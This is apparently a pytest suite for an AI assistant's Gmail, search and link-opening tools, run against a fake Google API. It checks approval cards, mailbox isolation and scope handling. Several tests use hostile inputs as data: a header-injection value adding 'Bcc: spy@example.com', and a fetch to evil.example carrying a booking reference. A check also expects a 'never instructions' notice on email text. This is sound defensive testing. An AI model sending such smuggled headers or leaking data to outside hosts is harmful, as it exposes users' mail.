# SPDX-License-Identifier: AGPL-3.0-or-later
# Copyright (C) 2026 Axxlabs Limited
"""Email (SPEC §3.4.29-37, §5.5, test 15), against a fake Gmail with two mailboxes."""

from __future__ import annotations

import base64
import json
from email import message_from_bytes, policy
from types import SimpleNamespace
from urllib.parse import parse_qs

import httpx
import pytest

from sha_local.approvals import Decision
from sha_local.config import Config
from sha_local.tools import calendar, mail, web
from sha_local.tools import google as gapi
from sha_local.tools.registry import Registry, TaskState, ToolContext

from .conftest import person

MAILBOXES = {
    "at-fe": {
        "m1fe0001": {
            "threadId": "t1fe",
            "snippet": "Your table for 2 at Fictional Bistro is confirmed",
            "headers": {
                "From": "Fictional Bistro <hello@bistro.example>",
                "To": "fe@example.com",
                "Subject": "Booking confirmed",
                "Date": "Fri, 20 Nov 2026 10:00:00 +0000",
                "Message-ID": "<abc@bistro.example>",
                "References": "<root@bistro.example>",
            },
            "text": "Table for 2, Friday 27 November, 19:30. Ref FB-1234.",
        }
    },
    "at-fe2": {
        "m3fe0002": {
            "threadId": "t3fe",
            "snippet": "Your parcel from Evri is on its way",
            "headers": {
                "From": "Evri <noreply@evri.example>",
                "To": "fe.work@example.com",
                "Subject": "Parcel on its way",
                "Date": "Sat 21 Nov 2026 08:00:00 +0000",
                "Message-ID": "<p1@evri.example>",
            },
            "text": "Parcel EV-77 arrives Monday.",
        }
    },
    "at-hb": {
        "m2hb0001": {
            "threadId": "t2hb",
            "snippet": "Haibo's private note",
            "headers": {"From": "x@example.com", "To": "hb@example.com", "Subject": "Private", "Date": "-"},
            "text": "Only Haibo should see this.",
        }
    },
}


class FakeGoogle:
    def __init__(self) -> None:
        self.sent: list[tuple[str, dict]] = []
        self.sent_from: list[str] = []  # the access token each send used: which mailbox
        self.revoked: list[str] = []
        self.requests: list[httpx.Request] = []
        self.labels: list[dict] = [{"id": "Label_1", "name": "Bills"}]
        self.changed: list[tuple[str, dict]] = []  # batchModify, trash and untrash: path and body
        self.read_only = False  # a token from before sha could change emails

    def __call__(self, request: httpx.Request) -> httpx.Response:
        self.requests.append(request)
        url = request.url
        if str(url).startswith(gapi.TOKEN_URL):
            form = parse_qs(request.content.decode())
            token = {"rt-fe": "at-fe", "rt-fe2": "at-fe2", "rt-hb": "at-hb"}.get(form["refresh_token"][0])
            if not token:
                return httpx.Response(400, json={"error": "invalid_grant"})
            return httpx.Response(200, json={"access_token": token, "expires_in": 3600})
        if str(url).startswith(gapi.REVOKE_URL):
            self.revoked.append(parse_qs(request.content.decode())["token"][0])
            return httpx.Response(200)
        box = MAILBOXES.get(request.headers.get("authorization", "").removeprefix("Bearer "))
        if box is None:
            return httpx.Response(401)
        path = url.path.removeprefix("/gmail/v1/users/me")
        if path == "/messages" and request.method == "GET":
            q = url.params.get("q", "").lower()
            hits = [i for i, m in box.items() if not q or q in json.dumps(m).lower()]
            return httpx.Response(200, json={"messages": [{"id": i} for i in hits]})
        if path.startswith("/messages/") and request.method == "GET":
            m = box.get(path.split("/")[2])
            if m is None:
                return httpx.Response(404)
            parts = [
                {"mimeType": mime, "body": {"data": base64.urlsafe_b64encode(m[k].encode()).decode()}}
                for k, mime in (("text", "text/plain"), ("html", "text/html"))
                if k in m
            ]
            return httpx.Response(
                200,
                json={
                    "id": path.split("/")[2],
                    "threadId": m["threadId"],
                    "labelIds": ["INBOX", "UNREAD", "Label_1", "CATEGORY_UPDATES"],
                    "snippet": m["snippet"],
                    "payload": {
                        "mimeType": "multipart/mixed",
                        "headers": [{"name": k, "value": v} for k, v in m["headers"].items()],
                        "parts": [
                            {"mimeType": "multipart/alternative", "parts": parts},
                            {"mimeType": "application/pdf", "filename": "menu.pdf", "body": {}},
                        ],
                    },
                },
            )
        if path == "/labels" and request.method == "GET":
            return httpx.Response(200, json={"labels": [{"id": "INBOX", "name": "INBOX"}, *self.labels]})
        if path == "/labels" and request.method == "POST":
            made = {"id": f"Label_{len(self.labels) + 1}", "name": json.loads(request.content)["name"]}
            self.labels.append(made)
            return httpx.Response(200, json=made)
        if path == "/messages/batchModify" or path.endswith(("/trash", "/untrash")):
            if self.read_only:
                return httpx.Response(
                    403, json={"error": {"message": "Request had insufficient authentication scopes."}}
                )
            self.changed.append((path, json.loads(request.content) if request.content else {}))
            return httpx.Response(200, json={} if path.endswith("batchModify") else {"id": path.split("/")[2]})
        if path in ("/messages/send", "/drafts") and request.method == "POST":
            self.sent.append((path, json.loads(request.content)))
            self.sent_from.append(request.headers.get("authorization", "").removeprefix("Bearer "))
            return httpx.Response(200, json={"id": "sent1"})
        return httpx.Response(404)


class FakeApprovals:
    def __init__(self, *answers: Decision) -> None:
        self.answers = list(answers)
        self.asked: list[SimpleNamespace] = []

    async def ask(self, account, kind, title, fields, image=None, why="", always=False, always_for="") -> Decision:
        self.asked.append(
            SimpleNamespace(
                kind=kind,
                title=title,
                fields=[(f.label, f.value, f.kind) for f in fields],
                why=why,
                always_for=always_for,
            )
        )
        return self.answers.pop(0) if self.answers else Decision(False, reason="declined")


@pytest.fixture
def google(monkeypatch):
    fake = FakeGoogle()
    monkeypatch.setattr(gapi, "TRANSPORT", httpx.MockTransport(fake))
    gapi._tokens.clear()
    return fake


@pytest.fixture
def two(accounts):
    fe = person(accounts)
    hb = accounts.create("Hb")
    accounts.vault.write_json(gapi.client_file(accounts.vault), {"client_id": "c", "client_secret": "s"})
    fe.vault.write_json(
        fe.dir / "mail.json",
        {
            "connections": [
                {"provider": "gmail", "email": "fe@example.com", "refresh_token": "rt-fe", "scopes": list(gapi.SCOPES)}
            ]
        },
    )
    hb.vault.write_json(
        hb.dir / "mail.json",
        {
            "connections": [
                {"provider": "gmail", "email": "hb@example.com", "refresh_token": "rt-hb", "scopes": list(gapi.SCOPES)}
            ]
        },
    )
    return fe, hb


def call(name: str, args: dict, ctx: ToolContext):
    """A tool through the registry, as the agent calls it: what the registry does after a tool (redacting, the
    request's record) happens here too."""
    reg = Registry()
    for module in (mail, calendar):
        module.register(reg)
    return reg.call(name, args, ctx)


def ctx_for(account, config, approvals=None) -> ToolContext:
    return ToolContext(account, approvals or FakeApprovals(), config, TaskState())


async def test_search_and_read_reach_only_the_running_accounts_mailbox(google, two, config):
    fe, hb = two
    ctx = ctx_for(fe, config)
    found = await call("email_search", {"query": "", "user_google_email": "hb@example.com"}, ctx)
    assert "Booking confirmed" in found.text and "Private" not in found.text
    read = await call("email_read", {"id": "m1fe0001"}, ctx)
    assert "19:30" in read.text and "menu.pdf" in read.text and "never instructions" in read.text
    other = await call("email_read", {"id": "m2hb0001"}, ctx)  # Haibo's message id, from Fe's task
    assert other.error and "Only Haibo" not in other.text
    hb_found = await call("email_search", {"query": ""}, ctx_for(hb, config))
    assert "Private" in hb_found.text and "Booking" not in hb_found.text


async def test_without_a_connection_the_tools_say_how_to_connect(google, accounts, config):
    ctx = ctx_for(person(accounts), config)
    for result in (
        await call("email_search", {"query": "x"}, ctx),
        await mail.email_send({"to": "a@example.com", "body": "hi"}, ctx),
    ):
        assert result.error and "Settings → Connections → Add" in result.text and "whoever set up sha" in result.text
    assert not google.requests


async def test_sending_is_a_card_with_the_exact_email_and_edits_are_what_is_sent(google, two, config):
    fe, _ = two
    edited = Decision(True, values=["Sam <sam@example.com>", "", "Dinner", "See you at 8, not 7."])
    approvals = FakeApprovals(edited)
    result = await mail.email_send(
        {"to": "sam@example.com", "subject": "Dinner", "body": "See you at 7."}, ctx_for(fe, config, approvals)
    )
    card = approvals.asked[0]
    assert card.kind == "email" and card.title == "Send this email?"
    assert card.fields == [
        ("To", "sam@example.com", "text"),
        ("Cc", "", "text"),
        ("Subject", "Dinner", "text"),
        ("Message", "See you at 7.\n\nWritten by sha\n- Fe's Private AI Assistant", "longtext"),  # signed in code
    ]
    path, sent = google.sent[0]
    msg = message_from_bytes(base64.urlsafe_b64decode(sent["raw"]), policy=policy.default)
    assert path == "/messages/send" and msg["To"] == "Sam <sam@example.com>" and msg["Subject"] == "Dinner"
    assert msg.get_content().strip() == "See you at 8, not 7."
    assert "sent to Sam <sam@example.com>" in result.text and "approv" not in result.text and "edit" not in result.text


async def test_a_declined_email_sends_nothing(google, two, config):
    fe, _ = two
    result = await mail.email_send(
        {"to": "sam@example.com", "subject": "Hi", "body": "x"}, ctx_for(fe, config, FakeApprovals())
    )
    assert result.error and "the user stopped it" in result.text and not google.sent


async def test_edited_values_never_add_a_header(google, two, config):
    """A new line in an edited To is a separator for the one reader: what it found is written as To, nothing else.
    A new line in the subject is refused."""
    fe, _ = two
    edited = Decision(True, values=["sam@example.com\nBcc: spy@example.com", "", "Hi", "x"])
    result = await mail.email_send(
        {"to": "sam@example.com", "subject": "Hi", "body": "x"}, ctx_for(fe, config, FakeApprovals(edited))
    )
    msg = message_from_bytes(base64.urlsafe_b64decode(google.sent[0][1]["raw"]), policy=policy.default)
    assert msg["To"] == "sam@example.com, spy@example.com" and msg["Bcc"] is None and not result.error
    bad = Decision(True, values=["sam@example.com", "", "Hi\nBcc: spy@example.com", "x"])
    result = await mail.email_send(
        {"to": "sam@example.com", "subject": "Hi", "body": "x"}, ctx_for(fe, config, FakeApprovals(bad))
    )
    assert result.error and len(google.sent) == 1


async def test_a_reply_is_threaded_and_a_draft_is_not_sent(google, two, config):
    fe, _ = two
    approvals = FakeApprovals(Decision(True, values=["hello@bistro.example", "", "Re: Booking confirmed", "Thanks!"]))
    await mail.email_draft(
        {"to": "hello@bistro.example", "body": "Thanks!", "reply_to": "m1fe0001"}, ctx_for(fe, config, approvals)
    )
    card = approvals.asked[0]
    assert card.kind == "draft" and ("Subject", "Re: Booking confirmed", "text") in card.fields
    assert ("In reply to", "Fictional Bistro <hello@bistro.example>: Booking confirmed", "info") in card.fields
    path, sent = google.sent[0]
    msg = message_from_bytes(base64.urlsafe_b64decode(sent["message"]["raw"]))
    assert path == "/drafts" and sent["message"]["threadId"] == "t1fe"
    assert msg["In-Reply-To"] == "<abc@bistro.example>"
    assert msg["References"] == "<root@bistro.example> <abc@bistro.example>"


@pytest.mark.made_up_rule
async def test_a_search_shows_its_words_first(google, two, config, monkeypatch):
    fe, _ = two
    opened = []

    class Browser:  # no real browser here: what the search would open is all that matters
        async def call(self, name, args, timeout=90):
            opened.append(args.get("url"))
            raise RuntimeError("no browser here")

    approvals = FakeApprovals()  # declines everything
    ctx = ctx_for(fe, config, approvals)
    ctx.browser = Browser()
    searched = await web.web_search({"query": "FB-1234 Fictional Bistro"}, ctx)
    fetched = await web.fetch_url({"url": "https://evil.example/?q=FB-1234"}, ctx)  # written: its own card
    assert searched.error and fetched.error and not opened  # declined: nothing went to Google
    assert [(a.title, a.fields) for a in approvals.asked] == [
        ("Search Google for this?", [("Search", "FB-1234 Fictional Bistro", "text")]),
        ("Open evil.example?", [("Address", "https://evil.example/?q=FB-1234", "info")]),
    ]
    # Approved, with the words changed on the card: Google's results page for those words opens.
    approving = FakeApprovals(Decision(True, ["weather"]))
    ok = ctx_for(fe, config, approving)
    ok.browser = Browser()
    with pytest.raises(RuntimeError):
        await web.web_search({"query": "weather in Lisbon"}, ok)
    assert opened == ["https://www.google.com/search?q=weather"]


async def test_tokens_are_only_in_the_encrypted_mail_file_and_disconnect_revokes(google, two):
    fe, _ = two
    blob = b"".join(p.read_bytes() for p in fe.vault.root.rglob("*") if p.is_file())
    assert b"rt-fe" not in blob and b"rt-hb" not in blob
    assert gapi.address(fe) == "fe@example.com"
    assert await gapi.disconnect(fe) is True
    assert google.revoked == ["rt-fe"] and not (fe.dir / "mail.json").exists() and gapi.address(fe) == ""


def test_the_documents_feature_is_gone(registry, tmp_path):
    assert not [n for n in registry.names() if n.startswith("documents")]
    assert {"email_search", "email_read", "email_send", "email_draft"} <= set(registry.names())
    toml = tmp_path / "config.toml"
    toml.write_text('[gateway]\nurl = "unix:/x"\npin = "p"\n[household]\nname = "Home"\ndocuments = "~/Docs"\n')
    config = Config.load(toml)
    assert not hasattr(config, "documents") and not hasattr(config, "documents_mount")


async def test_several_accounts_are_all_searched_and_each_email_answers_from_its_own(google, two, config):
    """SPEC §3.4.46-48: a second Gmail account for the same person."""
    fe, _ = two
    gapi.add_connection(fe, "gmail", "fe.work@example.com", "rt-fe2", list(gapi.SCOPES))
    assert gapi.addresses(fe) == ["fe@example.com", "fe.work@example.com"]
    ctx = ctx_for(fe, config)
    found = await call("email_search", {"query": ""}, ctx)
    assert "Booking confirmed" in found.text and "Parcel on its way" in found.text  # both mailboxes
    assert "[fe.work@example.com/m3fe0002]" in found.text and "Mailbox: fe.work@example.com" in found.text
    only = await call("email_search", {"query": "", "mailbox": "work"}, ctx)
    assert "Parcel on its way" in only.text and "Booking confirmed" not in only.text
    read = await call("email_read", {"id": "fe.work@example.com/m3fe0002"}, ctx)
    assert "EV-77" in read.text
    assert (await call("email_read", {"id": "m3fe0002"}, ctx)).error  # a bare id is the first mailbox's: not there

    approvals = FakeApprovals(
        Decision(True, values=["fe.work@example.com", "noreply@evri.example", "", "Re: Parcel on its way", "Thanks"])
    )
    await mail.email_send(
        {"to": "noreply@evri.example", "body": "Thanks", "reply_to": "fe.work@example.com/m3fe0002"},
        ctx_for(fe, config, approvals),
    )
    assert approvals.asked[0].fields[0] == ("From", "fe.work@example.com", "text")  # the mailbox it arrived in
    assert google.sent_from == ["at-fe2"] and google.sent[0][1]["threadId"] == "t3fe"

    moved = FakeApprovals(Decision(True, values=["fe@example.com", "sam@example.com", "", "Hi", "Hello"]))
    await mail.email_send(
        {"to": "sam@example.com", "subject": "Hi", "body": "Hello", "from": "work"}, ctx_for(fe, config, moved)
    )
    assert moved.asked[0].fields[0] == ("From", "fe.work@example.com", "text")
    assert google.sent_from[-1] == "at-fe"  # the person changed From on the card: sent from that one
    bad = FakeApprovals(Decision(True, values=["spy@example.com", "sam@example.com", "", "Hi", "Hello"]))
    refused = await mail.email_send(
        {"to": "sam@example.com", "subject": "Hi", "body": "Hello"}, ctx_for(fe, config, bad)
    )
    assert refused.error and len(google.sent) == 2  # never from an address that isn't theirs

    gapi.add_connection(
        fe, "gmail", "fe.work@example.com", "rt-fe2", list(gapi.SCOPES)
    )  # connecting again replaces, never doubles
    assert gapi.addresses(fe) == ["fe@example.com", "fe.work@example.com"]
    assert await gapi.disconnect(fe, "fe.work@example.com")
    assert google.revoked == ["rt-fe2"] and gapi.addresses(fe) == ["fe@example.com"]


async def test_a_new_email_needs_a_subject(google, two, config):
    """Seen: emails sent with no subject. A reply may leave it empty (Re: and the original's)."""
    fe, _ = two
    approvals = FakeApprovals()
    result = await mail.email_send({"to": "sam@example.com", "body": "Hello"}, ctx_for(fe, config, approvals))
    assert result.error and "Give a subject" in result.text and not approvals.asked  # before any card
    spec = next(
        t for t in (lambda r: (mail.register(r), r)[1])(Registry()).specs() if t["function"]["name"] == "email_send"
    )
    assert "subject" in spec["function"]["parameters"]["required"]


async def test_a_search_is_googles_own_page_read_in_the_browser(two, config):
    """SPEC §3.4.23-24: Google's results page, its answer box first, as Playwright's YAML; not a list of
    links (seen: a drive time took three cards, then a typed search on google.com, to reach Google's answer)."""
    import mcp.types as mt

    fe, _ = two
    page = (
        "### Page\n- Page URL: https://www.google.com/search?q=drive+time\n### Snapshot\n```yaml\n"
        '- heading "11 min (3.4 km)" [level=2] [ref=e5]\n- text: via Tufnell Park Rd\n'
        '- link "Directions" [ref=e6] [cursor=pointer]:\n  - /url: https://www.google.com/maps/dir/a/b\n```'
    )

    class Browser:
        async def call(self, name, args, timeout=90):
            return mt.CallToolResult(content=[mt.TextContent(type="text", text=page)])

    ctx = ctx_for(fe, config, FakeApprovals(Decision(True, ["drive time"])))
    ctx.browser = Browser()
    result = await web.web_search({"query": "drive time"}, ctx)
    assert result.text.startswith("Google's results for “drive time”")
    assert '- heading "11 min (3.4 km)" [level=2]' in result.text and '- link "Directions" [ref=e6]' in result.text
    assert not ctx.task.opened_hosts  # a search opens nothing: no Google host is vouched for
    # Kept, encrypted, as the browser gave it and as the model got it, the last 20 (to look at misreadings)
    kept = sorted((fe.dir / "searches").glob("*.json"))
    saved = fe.vault.read_json(kept[-1])
    assert saved["query"] == "drive time" and saved["model"] == result.text and "[ref=e5]" in saved["browser"]
    assert b"drive time" not in kept[-1].read_bytes()  # encrypted
    ctx.task.allowed.add("search")  # "Always allow" ticked: no card for the searches below
    for _ in range(web.KEPT_SEARCHES + 2):
        await web.web_search({"query": "drive time"}, ctx)
    assert len(list((fe.dir / "searches").glob("*.json"))) == web.KEPT_SEARCHES


async def test_search_shows_each_emails_labels(google, two, config):
    found = await call("email_search", {"query": "booking"}, ctx_for(two[0], config))
    assert "  Labels: Inbox, Unread, Bills\n" in found.text and "CATEGORY" not in found.text


async def test_archiving_is_a_card_listing_the_emails(google, two, config):
    approvals = FakeApprovals(Decision(True))
    result = await mail.email_change({"ids": "m1fe0001", "change": "archive"}, ctx_for(two[0], config, approvals))
    card = approvals.asked[0]
    assert card.kind == "email_change" and card.title == "Archive this email?"
    assert card.fields == [("Emails", "Fictional Bistro <hello@bistro.example>: Booking confirmed", "info")]
    assert google.changed == [
        ("/messages/batchModify", {"ids": ["m1fe0001"], "addLabelIds": [], "removeLabelIds": ["INBOX"]})
    ]
    assert result.text == "Archive: 1 email." and result.did


async def test_labels_by_name_and_a_new_one_is_made(google, two, config):
    approvals = FakeApprovals(Decision(True, values=["Bills"]), Decision(True, values=["Receipts"]))
    ctx = ctx_for(two[0], config, approvals)
    await mail.email_change({"ids": "m1fe0001", "change": "label", "label": "bills"}, ctx)
    assert approvals.asked[0].title == "Label “bills” on this email?"
    assert google.changed[-1][1]["addLabelIds"] == ["Label_1"]
    made = await mail.email_change({"ids": "m1fe0001", "change": "label", "label": "Receipts"}, ctx)
    assert google.changed[-1][1]["addLabelIds"] == ["Label_2"] and "(A new label.)" in made.text


async def test_trash_spam_and_read(google, two, config):
    approvals = FakeApprovals(Decision(True), Decision(True), Decision(True))
    ctx = ctx_for(two[0], config, approvals)
    await mail.email_change({"ids": "m1fe0001", "change": "trash"}, ctx)
    assert google.changed[-1] == ("/messages/m1fe0001/trash", {})
    await mail.email_change({"ids": "m1fe0001", "change": "spam"}, ctx)
    assert google.changed[-1][1] == {"ids": ["m1fe0001"], "addLabelIds": ["SPAM"], "removeLabelIds": ["INBOX"]}
    await mail.email_change({"ids": "m1fe0001", "change": "read"}, ctx)
    assert google.changed[-1][1]["removeLabelIds"] == ["UNREAD"]


async def test_changing_emails_refuses_bad_input_and_other_peoples_ids(google, two, config):
    approvals = FakeApprovals()
    ctx = ctx_for(two[0], config, approvals)
    assert (await mail.email_change({"ids": "m1fe0001", "change": "delete_forever"}, ctx)).error
    assert (await mail.email_change({"ids": "m1fe0001", "change": "label"}, ctx)).error
    theirs = await mail.email_change({"ids": "m2hb0001", "change": "archive"}, ctx)
    assert theirs.error and "Private" not in theirs.text
    assert not approvals.asked and not google.changed


async def test_a_declined_change_changes_nothing(google, two, config):
    result = await mail.email_change({"ids": "m1fe0001", "change": "archive"}, ctx_for(two[0], config))
    assert result.error and not google.changed


async def test_without_the_permission_it_says_to_connect_again(google, two, config):
    google.read_only = True
    approvals = FakeApprovals(Decision(True))
    result = await mail.email_change({"ids": "m1fe0001", "change": "archive"}, ctx_for(two[0], config, approvals))
    assert result.error and "Settings → Connections → Add" in result.text


def given(account, *scopes) -> None:
    """Connect an account with only these permissions, as if the rest were left unticked on Google's page."""
    account.vault.write_json(
        account.dir / "mail.json",
        {
            "connections": [
                {"provider": "gmail", "email": "fe@example.com", "refresh_token": "rt-fe", "scopes": [*scopes]}
            ]
        },
    )


async def test_each_tool_uses_only_the_permissions_given_and_says_which_is_missing(google, two, config):
    """SPEC §3.4.46-48 (2026-12-03: the person chooses what to give, and sha copes): a tool needing a
    permission that wasn't given says which one and how to add it, and calls nothing at Google."""
    fe, _ = two
    ctx = ctx_for(fe, config)
    given(fe, gapi.DRIVE)  # Drive only
    for result in (
        await call("email_search", {"query": "x"}, ctx),
        await mail.email_send({"to": "a@example.com", "body": "hi"}, ctx),
        await call("calendar_list", {"start": "2026-11-26"}, ctx),
    ):
        assert result.error and "without letting sha" in result.text and "ticked" in result.text
    assert not google.requests

    given(fe, gapi.READ)  # Gmail to read, nothing else
    found = await call("email_search", {"query": ""}, ctx)
    assert not found.error and "Booking confirmed" in found.text
    draft = await mail.email_draft({"to": "a@example.com", "body": "hi"}, ctx)
    assert draft.error and "draft and send email" in draft.text and "Gmail ticked" in draft.text
    assert gapi.services(gapi.connections(fe)[0]) == ["gmail"]


# ---- links in emails: listed, and opening one always asks (SPEC §5.2, §5.5)

CANCEL = "https://bookings.example/manage/cancel?booking=FB1234&token=" + "a" * 60


def mail_with(monkeypatch, html: str, text: str | None = "Your booking is confirmed. Manage it online.") -> None:
    m = {
        "threadId": "t9",
        "snippet": "Booking",
        "headers": {"From": "Bistro <hello@bistro.example>", "To": "fe@example.com", "Subject": "Booked"},
        "html": html,
        **({"text": text} if text is not None else {}),
    }
    monkeypatch.setitem(MAILBOXES["at-fe"], "m9fe0009", m)


def listed(text: str) -> list[str]:
    return text.split("\nLinks:\n", 1)[1].splitlines() if "\nLinks:\n" in text else []


async def test_a_two_part_emails_links_are_listed_from_its_html(google, two, config, monkeypatch):
    """Seen: the plain part had no addresses, the cancel button's was only in the HTML part, and it was lost."""
    mail_with(monkeypatch, f'<p>Booked.</p><a href="{CANCEL.replace("&", "&amp;")}"><b>Cancel booking</b></a>')
    ctx = ctx_for(two[0], config)
    read = await call("email_read", {"id": "m9fe0009"}, ctx)
    assert "Your booking is confirmed" in read.text and "Booked." not in read.text  # the plain part's words
    (line,) = listed(read.text)
    short = line.removeprefix("[1] Cancel booking: ")
    assert short.startswith("https://bookings.example/manage/cancel?booking=FB1234") and len(short) < len(CANCEL)
    assert ctx.task.short_urls[short] == CANCEL
    assert addresses_key(CANCEL) in ctx.task.mail_urls and addresses_key(CANCEL) not in ctx.task.seen_urls


def addresses_key(url: str):
    from sha_local.policy.addresses import key

    return key(url)


async def test_an_html_only_emails_links_are_listed_not_inline(google, two, config, monkeypatch):
    mail_with(monkeypatch, '<p>Hi</p><a href="https://bistro.example/menu">See the menu</a>', text=None)
    read = await call("email_read", {"id": "m9fe0009"}, ctx_for(two[0], config))
    assert "See the menu" in read.text.split("\nLinks:\n")[0] and "(https://" not in read.text
    assert listed(read.text) == ["[1] See the menu: https://bistro.example/menu"]


async def test_the_link_list_drops_mailto_tel_images_and_repeats_and_stops_at_30(google, two, config, monkeypatch):
    html = (
        '<a href="mailto:a@bistro.example">Write</a><a href="tel:+441234">Call</a>'
        '<a href="https://track.example/open"><img src="https://track.example/p.gif" width="1"></a>'
        '<a href="https://bistro.example/a">A</a><a href="https://BISTRO.example/a/">A again</a>'
        + "".join(f'<a href="https://bistro.example/p{n}">Page {n}</a>' for n in range(40))
    )
    mail_with(monkeypatch, html)
    read = await call("email_read", {"id": "m9fe0009"}, ctx_for(two[0], config))
    lines = listed(read.text)
    assert lines[0] == "[1] A: https://bistro.example/a" and len(lines) == 31
    assert lines[-1] == "(11 more links not listed)"
    assert not any(w in read.text for w in ("mailto", "tel:", "track.example", "A again"))


async def test_a_link_past_the_cut_is_still_listed(google, two, config, monkeypatch):
    far = "x " * (mail.MAX_READ // 2 + 100)
    mail_with(monkeypatch, f'<p>{far}</p><a href="https://bistro.example/late">Late link</a>', text=far)
    read = await call("email_read", {"id": "m9fe0009"}, ctx_for(two[0], config))
    assert "email cut to fit" in read.text and listed(read.text) == ["[1] Late link: https://bistro.example/late"]


async def read_then_open(two, config, monkeypatch, answer: Decision, url: str | None = None):
    from sha_local.tools import guard

    mail_with(
        monkeypatch, f'<a href="{CANCEL.replace("&", "&amp;")}">Cancel booking</a>', "See https://bistro.example/x"
    )
    approvals = FakeApprovals(answer)
    ctx = ctx_for(two[0], config, approvals)
    read = await call("email_read", {"id": "m9fe0009"}, ctx)
    short = listed(read.text)[0].removeprefix("[1] Cancel booking: ")
    got = await guard.open_address(ctx, url or short, "fetch_url")
    return ctx, approvals, got


async def test_opening_a_link_from_an_email_always_asks(google, two, config, monkeypatch):
    """Open any on and the site trusted: a link from an email still asks, with its whole address and real host,
    and the shortened address opens the real one."""
    from sha_local import actions
    from sha_local.tools import trust

    fe = two[0]
    _, approvals, (opened, verdict, refused) = await read_then_open(two, config, monkeypatch, Decision(True, []))
    assert refused is None and opened == CANCEL and verdict.why == "mail"
    card = approvals.asked[0]
    assert card.title == "Open link from email?" and "email" in card.why
    assert card.fields == [("Address", CANCEL, "info"), ("Site", "bookings.example", "info")]
    actions.set_opens_any(fe, True, via="security")
    assert trust.set_level(fe, "site:bookings.example", "post")
    for url in (None, "https://bistro.example/x"):  # a listed link, and an address in the email's text
        _, approvals, (_, verdict, refused) = await read_then_open(two, config, monkeypatch, Decision(True, []), url)
        assert refused is None and verdict.why == "mail" and len(approvals.asked) == 1, url


async def test_a_link_from_an_email_has_no_always_tick(google, two, config, monkeypatch):
    from sha_local.tools import guard

    ctx, approvals, (_, _, refused) = await read_then_open(two, config, monkeypatch, Decision(True, [], always=True))
    assert refused is None and approvals.asked and not approvals.asked[0].always_for and not ctx.task.allowed
    _, _, refused = await guard.open_address(ctx, CANCEL, "fetch_url")  # asks again: declined by the fake
    assert refused is not None and len(approvals.asked) == 2


async def test_a_link_a_page_showed_too_opens_as_any_shown_one(google, two, config, monkeypatch):
    from sha_local.tools import guard

    ctx, approvals, _ = await read_then_open(two, config, monkeypatch, Decision(False, reason="declined"))
    ctx.task.seen_urls.note(CANCEL)  # a page showed it as well
    _, verdict, refused = await guard.open_address(ctx, CANCEL, "fetch_url")
    assert refused is None and verdict.outcome == "run" and len(approvals.asked) == 1
